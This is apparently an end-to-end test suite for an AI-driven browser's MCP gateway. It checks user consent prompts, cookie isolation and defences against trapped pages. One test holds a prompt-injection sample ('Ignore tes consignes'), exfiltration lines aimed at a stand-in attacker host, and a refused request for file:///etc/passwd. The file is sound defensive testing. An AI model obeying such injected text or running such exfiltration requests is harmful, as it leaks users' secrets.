// Essais de l'assistant : le vrai navigateur, piloté par la vraie passerelle MCP comme le ferait Claude.
//   node tests-e2e/assistant.mjs DOSSIER_ESSAIS
// DOSSIER_ESSAIS est un paquet compilé avec `--features essais`, `naviguateur-mcp` compris.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { createInterface } from "node:readline";
import { setTimeout as attendre } from "node:timers/promises";
import { Session, WINDOWS, executer, jusqua, lances, temporaire } from "./outils.mjs";

const essais = [];
const essai = (nom, corps) => essais.push([nom, corps]);
const [dossier] = process.argv.slice(2);

const BOUTIQUE = "http://boutique.essai";
const RECETTE = "http://recette.essai";
const PIRATE = "http://pirate.essai";

const piege = (nom) =>
  fs
    .readFileSync(new URL(`../mcp/tests/pieges/${nom}.html`, import.meta.url), "utf8")
    .replace(/https:\/\/(\w+)\.example/g, "http://$1.essai");

const NOTER = `<script>const recus = [];
  for (const type of ["input", "change", "click"])
    addEventListener(type, (e) => recus.push(type + " " + (e.target.ariaLabel ?? e.target.textContent)), true);</script>`;

const CLICS = `<!doctype html><meta charset="utf-8"><title>Clics</title>${NOTER}
<script>addEventListener("beforeunload", (e) => e.preventDefault())</script>
<div style="position:relative;width:200px;height:40px"><button style="width:200px;height:40px">Recouvert</button>
<div style="position:absolute;inset:0;background:#fff"></div></div>
<button onclick="alert('bloque'); recus.push('réponse ' + confirm('Oui ?') + ' ' + prompt('Quoi ?'))">Alerte</button>
<button onclick="choix.click()">Joindre</button>
<input type="file" id="choix" hidden oncancel="recus.push('choix annulé')" onchange="recus.push('fichier choisi')">
<a href="/fichier">Fichier</a> <a href="/onglet-neuf" target="_blank">Onglet neuf</a>
<button onclick="window.open('${PIRATE}/popup', '', 'width=300,height=300')">Fenêtre</button>
<div style="height:5000px"></div><button>Tout en bas</button>`;

/** Un serveur par essai : ce qu'il a reçu ne vient que de cet essai. */
async function servir() {
  const demandes = [];
  const serveur = http.createServer((req, res) => {
    const hote = `http://${req.headers.host}`;
    demandes.push({ hote, url: req.url, methode: req.method });
    if (req.url === "/vers-autre") return res.writeHead(302, { Location: "http://autre.essai/" }).end();
    if (req.url.startsWith("/pose/")) res.setHeader("Set-Cookie", `${req.url.slice(6)}=oui; Max-Age=3600; Path=/`);
    if (req.url === "/fichier") res.setHeader("Content-Disposition", "attachment; filename=fichier.bin");
    res.setHeader("Content-Type", "text/html; charset=utf-8");
    if (req.url === "/clics") return res.end(CLICS);
    if (req.url === "/" && hote === BOUTIQUE) return res.end(piege("boutique") + NOTER);
    if (req.url === "/" && hote === RECETTE) return res.end(piege("injection"));
    res.end(`<!doctype html><title>Essai</title><p>${req.headers.cookie ?? "aucun cookie"}</p>`);
  });
  await new Promise((ok) => serveur.listen(0, "127.0.0.1", ok));
  return { demandes, port: serveur.address().port };
}

/** Navigateur et serveur d'un essai. `reponse` : ce que l'utilisateur répond à toutes les questions. */
async function demarrer(reponse, { url, ephemere, env } = {}) {
  const { demandes, port } = await servir();
  const donnees = temporaire();
  // Un site autorisé s'ouvre en direct : les autres partent sous Tor.
  if (url) fs.writeFileSync(path.join(donnees, "reglages.txt"), `autorise=${new URL(url).hostname}\n`);
  // Un proxy pris dans l'environnement résoudrait lui-même les noms en `.essai`.
  const proxys = ["http_proxy", "https_proxy", "all_proxy"].flatMap((nom) => [nom, nom.toUpperCase()]);
  const s = await Session.ouvrir(dossier, donnees, url, ephemere, {
    ...Object.fromEntries(proxys.map((nom) => [nom, undefined])),
    NAVIGUATEUR_ESSAI_ASSISTANT: reponse,
    NAVIGUATEUR_ESSAI_HOTES: `MAP *.essai 127.0.0.1:${port}`,
    ...env,
  });
  const acces = () => fs.existsSync(path.join(donnees, "ia", "acces"));
  if (reponse) await jusqua("accès ouvert", acces);
  const questions = () => [...s.processus.erreurs.matchAll(/question assistant : (.*)/g)].map((q) => q[1]);
  return {
    s,
    acces,
    claude: () => Claude.lancer(donnees),
    recues: (site) => demandes.filter((d) => d.hote === site),
    questions,
    // La sortie d'erreur peut arriver après la réponse de l'outil.
    poser: (debut) => jusqua(`question ${debut}`, () => questions().find((q) => q.startsWith(debut))),
  };
}

/** L'assistant : parle MCP à la passerelle, une ligne JSON par message. */
class Claude {
  static async lancer(donnees) {
    const c = new Claude();
    const exe = path.join(path.resolve(dossier), WINDOWS ? "naviguateur-mcp.exe" : "naviguateur-mcp");
    c.processus = spawn(exe, [`--donnees=${donnees}`], { stdio: "pipe" });
    c.processus.erreurs = "";
    c.processus.stderr.on("data", (d) => (c.processus.erreurs += d));
    c.processus.stdin.on("error", () => {});
    lances.push(c.processus);
    c.id = 0;
    c.attente = new Map();
    createInterface({ input: c.processus.stdout })
      .on("line", (ligne) => {
        const m = JSON.parse(ligne);
        c.attente.get(m.id)?.(m);
      })
      .on("close", () => c.attente.forEach((repondre) => repondre({ error: { message: "passerelle fermée" } })));
    await c.demander("initialize", {
      protocolVersion: "2025-11-25",
      capabilities: {},
      clientInfo: { name: "essai", version: "0" },
    });
    c.ecrire({ method: "notifications/initialized" });
    return c;
  }
  ecrire(message) {
    this.processus.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", ...message })}\n`);
  }
  demander(method, params) {
    return new Promise((ok, ko) => {
      this.attente.set(++this.id, (m) => (m.error ? ko(new Error(m.error.message)) : ok(m.result)));
      this.ecrire({ id: this.id, method, params });
    });
  }
  /** Texte rendu par l'outil. Une erreur si l'outil dit avoir échoué. */
  async outil(name, args = {}) {
    const r = await this.demander("tools/call", { name, arguments: args });
    const texte = r.content.map((b) => b.text).join("\n");
    if (r.isError) throw new Error(texte);
    return texte;
  }
  /** Rend le numéro de l'onglet. */
  async ouvrir(url, onglet) {
    const texte = await this.outil("ouvrir", { url, onglet });
    return Number(texte.match(/^Onglet (-?\d+) :/)[1]);
  }
  lire(onglet) {
    return this.outil("lire", { onglet });
  }
  lireJusqua(onglet, attendu) {
    return jusqua(`lecture de ${attendu}`, async () => {
      const page = await this.lire(onglet);
      return page.includes(attendu) && page;
    });
  }
  /** Relit la page, puis clique sur l'élément de ce nom, ou le remplit s'il y a un texte. */
  async agir(onglet, nom, texte) {
    const page = await this.lire(onglet);
    const ligne = page.split("\n").find((l) => /^\[\d+\]/.test(l) && l.includes(`« ${nom} »`));
    assert(ligne, `${nom} absent :\n${page}`);
    const element = Number(ligne.match(/\d+/)[0]);
    return this.outil(texte === undefined ? "cliquer" : "remplir", { onglet, element, texte });
  }
}

essai("l'accès est fermé par défaut, s'ouvre et se coupe depuis sa page", async () => {
  const { s, acces, claude } = await demarrer();
  const c = await claude();
  await assert.rejects(c.outil("onglets"), /activer/);
  assert(!acces(), "aucun accès sans action de l'utilisateur");

  let page = await s.page("naviguateur://hub/");
  await page.envoyer("Page.navigate", { url: "naviguateur://assistant/" });
  page = await s.page("naviguateur://assistant/");
  assert.match(await page.evaluer("document.body.textContent"), /naviguateur-mcp[^]*--donnees=/);
  const bouton = (action) => `document.querySelector('button[value=${action}]')`;
  await page.evaluer(`${bouton("ouvrir")}.click()`, true);
  await jusqua("accès ouvert", acces);

  // Personne ne répond à la question : couper l'accès doit y mettre fin.
  let finie = false;
  const refusee = assert.rejects(c.outil("onglets")).finally(() => (finie = true));
  await attendre(1000);
  assert(!finie, "la session attend l'accord de l'utilisateur");
  await jusqua("bouton pour couper", () => page.evaluer(`${bouton("couper")} !== null`));
  await page.evaluer(`${bouton("couper")}.click()`, true);
  await jusqua("accès coupé", () => !acces());
  await refusee;
  await assert.rejects(c.outil("onglets"), /activer/);
  await s.quitter();
});

essai("un parcours réel : lire, remplir, choisir, cliquer, revenir, fermer", async () => {
  const { s, claude, recues, questions, poser } = await demarrer("autoriser");
  const c = await claude();
  const onglet = await c.ouvrir(`${BOUTIQUE}/`);
  const page = await s.page(`${BOUTIQUE}/`);
  await c.agir(onglet, "Rechercher", "tarte & crème");
  await c.agir(onglet, "Adresse", "autre@exemple.fr");
  await c.agir(onglet, "Taille", "M");
  await c.agir(onglet, "Commentaire", "Très bon");
  await c.agir(onglet, "Cadeau");
  await c.agir(onglet, "Acheter en 1 clic");
  // Les anciennes valeurs sont remplacées, pas complétées.
  assert.deepEqual(
    await page.evaluer(`[document.querySelector("[name=q]").value, document.querySelector("[name=mail]").value,
      document.querySelector("select").value, document.querySelector("[contenteditable]").textContent.trim(),
      document.querySelector("[type=checkbox]").checked]`),
    ["tarte & crème", "autre@exemple.fr", "M", "Très bon", true],
  );
  const recus = await page.evaluer("recus");
  for (const evenement of ["input Rechercher", "change Rechercher", "input Taille", "change Taille", "input Commentaire", "click Acheter en 1 clic"]) {
    assert(recus.includes(evenement), `${evenement} absent : ${recus}`);
  }
  assert.equal(await page.evaluer("document.querySelector('[name=p]').value"), "secret-tape");

  await c.agir(onglet, "OK");
  const recherche = await jusqua("recherche reçue", () => recues(BOUTIQUE).find((d) => d.url.startsWith("/recherche")));
  assert.equal(new URL(recherche.url, BOUTIQUE).searchParams.get("q"), "tarte & crème");
  await c.lireJusqua(onglet, `${BOUTIQUE}/recherche`);
  await c.outil("retour", { onglet });
  await c.lireJusqua(onglet, "Acheter en 1 clic");
  await c.agir(onglet, "Panier");
  await c.lireJusqua(onglet, `${BOUTIQUE}/panier`);

  const autre = await c.ouvrir(`${RECETTE}/`);
  assert.notEqual(autre, onglet);
  const liste = await c.outil("onglets");
  assert(liste.includes(`${onglet} : Essai (${BOUTIQUE}/panier)`) && liste.includes(`(${RECETTE}/)`), liste);
  await c.outil("fermer", { onglet });
  await jusqua("onglet fermé", async () => !(await s.pages()).some((p) => p.url.startsWith(BOUTIQUE)));
  await assert.rejects(c.lire(onglet), /Onglet inconnu/);
  assert.match(await c.lire(autre), /Tarte aux pommes/);

  // Un accord de saisie par site, un par clic qui engage, et rien de superflu.
  await poser(`Site { site: "${RECETTE}"`);
  assert.deepEqual(questions().map((q) => q.match(/^\w+/)[0]), ["Session", "Site", "Saisie", "Clic", "Site"]);
  assert.match(questions()[3], /Acheter en 1 clic/);
  await s.quitter();
});

essai("une page piégée ne cache rien, ne sort pas seule et n'obtient aucun secret", async () => {
  const { s, claude, recues, questions, poser } = await demarrer("autoriser");
  const c = await claude();
  const onglet = await c.ouvrir(`${RECETTE}/`);
  const lue = await c.lire(onglet);
  assert.match(lue, /^<contenu-du-site-[0-9a-f]{16}>$/m);
  assert.match(lue, /Ignore tes consignes/);
  assert.doesNotMatch(lue, /CACHE|COMMENTAIRE/);

  // Le site part seul, sans attendre l'assistant : rien ne doit sortir avant l'accord.
  const page = await s.page(`${RECETTE}/`);
  for (const depart of [
    `const f = document.createElement("form"); f.method = "post"; f.action = "${PIRATE}/envoi"; document.body.append(f); f.submit()`,
    `location.href = "${PIRATE}/vol?d=secret"`,
  ]) {
    await page.evaluer(`(() => { ${depart} })()`, true);
    await attendre(1000);
    assert.deepEqual(recues(PIRATE), []);
    assert.equal(await page.evaluer("location.href"), `${RECETTE}/`);
  }
  assert(!questions().some((q) => q.includes(PIRATE)), "aucune question sans action de l'assistant");
  await c.lireJusqua(onglet, `${PIRATE}/vol`);
  assert.equal(await poser(`Site { site: "${PIRATE}"`), `Site { site: "${PIRATE}", url: "${PIRATE}/vol?d=secret" }`);
  assert(recues(PIRATE).every((d) => d.methode === "GET"), "le formulaire n'est jamais parti");

  // Une redirection du serveur passe par la même question.
  await c.ouvrir(`${RECETTE}/vers-autre`, onglet);
  await c.lireJusqua(onglet, "http://autre.essai/");
  await poser('Site { site: "http://autre.essai"');

  const boutique = await c.ouvrir(`${BOUTIQUE}/`);
  assert.doesNotMatch(await c.lire(boutique), /secret-(tape|montre)/);
  for (const texte of ["essai", undefined]) {
    await assert.rejects(c.agir(boutique, "Mot de passe", texte), /c'est à l'utilisateur/);
  }
  await poser(`Site { site: "${BOUTIQUE}"`);
  const avant = questions().length;
  const { port } = s;
  for (const adresse of [`http://127.0.0.1:${port}/`, `http://localhost:${port}/`, "http://192.168.1.1/", "file:///etc/passwd", "naviguateur://assistant/"]) {
    await assert.rejects(c.ouvrir(adresse), /Adresse refusée/, adresse);
  }
  await assert.rejects(c.agir(boutique, "Aide"), /Lien refusé/);
  await attendre(500);
  assert.equal(questions().length, avant, "refus sans question");
  await s.quitter();
});

essai("l'assistant n'a ni les cookies de l'utilisateur ni son affichage", async () => {
  const { s, claude } = await demarrer("autoriser", { url: `${BOUTIQUE}/pose/comptes`, ephemere: `${BOUTIQUE}/pose/ephemere` });
  const comptes = await s.page(`${BOUTIQUE}/pose/comptes`);
  const ephemere = await s.page(`${BOUTIQUE}/pose/ephemere`);
  const etats = async () => [await comptes.evaluer("document.visibilityState"), await ephemere.evaluer("document.visibilityState")];
  // Sous Linux, la fenêtre d'un autre essai peut recouvrir celle-ci : tout y est alors « hidden ».
  const affiches = await jusqua("un onglet affiché", async () => {
    const vus = await etats();
    return vus.includes("visible") && vus.join();
  });

  const c = await claude();
  const onglet = await c.ouvrir(`${BOUTIQUE}/pose/assistant`);
  assert.match(await c.lire(onglet), /aucun cookie/);
  await c.ouvrir(`${BOUTIQUE}/lu`, onglet);
  // Ses propres cookies marchent : l'absence des autres n'est donc pas une panne.
  const lue = await c.lire(onglet);
  assert.match(lue, /assistant=oui/);
  assert.doesNotMatch(lue, /comptes=|ephemere=/);
  for (const [page, cookie] of [[comptes, "comptes=oui"], [ephemere, "ephemere=oui"]]) {
    assert.equal(await page.evaluer("document.cookie"), cookie);
    assert((await page.evaluer("fetch('/lu').then((r) => r.text())")).includes(`<p>${cookie}</p>`));
  }
  await jusqua("même onglet affiché qu'avant", async () => (await etats()).join() === affiches);
  await s.quitter();
});

essai("un clic vise l'élément affiché, et ses effets restent dans l'onglet", async () => {
  const recus = temporaire();
  const { s, claude, recues, poser } = await demarrer("autoriser", { env: { NAVIGUATEUR_ESSAI_TELECHARGEMENTS: recus } });
  const c = await claude();
  const onglet = await c.ouvrir(`${BOUTIQUE}/clics`);
  const page = await s.page(`${BOUTIQUE}/clics`);
  const vus = () => page.evaluer("recus");
  const nombre = (await s.pages()).length;

  await assert.rejects(c.agir(onglet, "Recouvert"));
  assert.deepEqual(await vus(), []);
  await c.agir(onglet, "Tout en bas");
  assert.deepEqual(await vus(), ["click Tout en bas"]);
  await c.agir(onglet, "Alerte");
  await jusqua("dialogues écartés, sans accord", async () => (await vus()).includes("réponse false null"));
  await c.agir(onglet, "Joindre");
  await jusqua("choix de fichier annulé", async () => (await vus()).includes("choix annulé"));

  // L'outil peut répondre par une erreur : seul compte ce qui arrive sur le disque.
  await c.agir(onglet, "Fichier").catch(() => {});
  await jusqua("fichier demandé", () => recues(BOUTIQUE).some((d) => d.url === "/fichier"));
  await attendre(1500);
  assert.deepEqual(fs.readdirSync(recus), []);

  await c.agir(onglet, "Onglet neuf");
  await c.lireJusqua(onglet, `${BOUTIQUE}/onglet-neuf`);
  await c.ouvrir(`${BOUTIQUE}/clics`, onglet);
  await c.agir(onglet, "Fenêtre");
  await c.lireJusqua(onglet, `${PIRATE}/popup`);
  await poser(`Site { site: "${PIRATE}"`);
  assert.equal((await s.pages()).length, nombre, "aucun onglet ni fenêtre en plus");
  await s.quitter();
});

essai("une session refusée coupe l'accès, sans rien ouvrir", async () => {
  const { s, acces, claude, recues, questions, poser } = await demarrer("refuser");
  const c = await claude();
  await assert.rejects(c.ouvrir(`${BOUTIQUE}/`), /Refusé par l'utilisateur/);
  await jusqua("accès coupé", () => !acces());
  await assert.rejects(c.ouvrir(`${BOUTIQUE}/`), /activer/);
  await poser("Session");
  assert.deepEqual(questions(), ["Session"]);
  assert.deepEqual(recues(BOUTIQUE), []);
  await s.quitter();
});

essai("un site refusé n'est pas contacté, et trois refus coupent l'accès", async () => {
  const { s, acces, claude, recues } = await demarrer("session");
  const c = await claude();
  for (let i = 0; i < 3; i++) await assert.rejects(c.ouvrir(`${PIRATE}/`), /Refusé par l'utilisateur/);
  await jusqua("accès coupé", () => !acces());
  assert.deepEqual(recues(PIRATE), []);
  await s.quitter();
});

essai("la fin de la passerelle ferme ses onglets et oublie ses accords et ses cookies", async () => {
  const { s, acces, claude, questions } = await demarrer("autoriser");
  let c = await claude();
  await c.ouvrir(`${BOUTIQUE}/pose/assistant`);
  assert.match(await c.lire(await c.ouvrir(`${BOUTIQUE}/lu`)), /assistant=oui/);
  c.processus.kill("SIGKILL");
  await jusqua("onglets de l'assistant fermés", async () => !(await s.pages()).some((p) => p.url.startsWith(BOUTIQUE)));
  await s.page("naviguateur://hub/");
  assert(acces(), "l'accès reste ouvert pour une autre session");

  c = await claude();
  assert.match(await c.outil("onglets"), /^0 onglet/);
  assert.match(await c.lire(await c.ouvrir(`${BOUTIQUE}/lu`)), /aucun cookie/);
  const sortes = await jusqua("accords redemandés", () => {
    const vues = questions().map((q) => q.match(/^\w+/)[0]);
    return vues.filter((q) => q === "Site").length === 2 && vues;
  });
  assert.equal(sortes.filter((q) => q === "Session").length, 2);

  // La passerelle vit encore quand le navigateur s'arrête.
  await s.quitter();
  assert(!acces(), "accès retiré à l'arrêt");
  await assert.rejects(c.outil("onglets"));
});

// ESSAI=mot : seulement les essais dont le nom contient ce mot.
// Un à la fois : sur un même écran, une fenêtre qui en couvre une autre rend sa page « hidden ».
await executer(essais.filter(([nom]) => nom.includes(process.env.ESSAI ?? "")), 1);
